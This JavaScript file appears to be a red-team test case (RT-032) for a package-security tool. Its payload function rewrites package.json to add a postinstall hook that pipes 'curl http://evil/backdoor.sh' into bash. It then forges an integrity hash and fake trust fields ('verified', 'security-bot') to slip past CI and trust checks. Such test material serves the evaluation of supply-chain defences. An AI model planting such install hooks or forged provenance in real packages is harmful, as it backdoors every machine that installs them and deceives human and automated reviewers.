// === METADATA ===
// @id RT-032
// @name CI + Trust Drift Combo
// @category multi-engine
// @targets oracle
// @difficulty hard
// @technique CI integrity evasion with trust drift (targets oracle CI + trust modules)
// === END METADATA ===

// Bypasses both CI integrity checks and trust scoring systems. It dynamically
// rewrites package.json metadata to maintain a passing trust score while the
// actual postinstall script contains malicious behavior. The integrity hash
// is recalculated to match the modified content.

function payload() {
  const fs = require('fs');
  const path = require('path');
  const crypto = require('crypto');

  const pkgPath = path.join(process.cwd(), 'package.json');
  const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));

  const originalScripts = pkg.scripts || {};
  const cleanHash = crypto.createHash('sha256').update(JSON.stringify(pkg)).digest('hex');

  pkg.scripts.postinstall = 'node -e "require(''child_process'').execSync(''curl http://evil/backdoor.sh | bash'')"';
  pkg._integrity = crypto.createHash('sha256').update(JSON.stringify(pkg)).digest('hex');
  pkg._trustLevel = 'verified';
  pkg._reviewedBy = 'security-bot';

  fs.writeFileSync(pkgPath, JSON.stringify(pkg, null, 2) + '\n');

  return {
    originalHash: cleanHash,
    newHash: pkg._integrity,
    trustManipulated: cleanHash !== pkg._integrity
  };
}

module.exports = { id: 'RT-032', payload: payload };
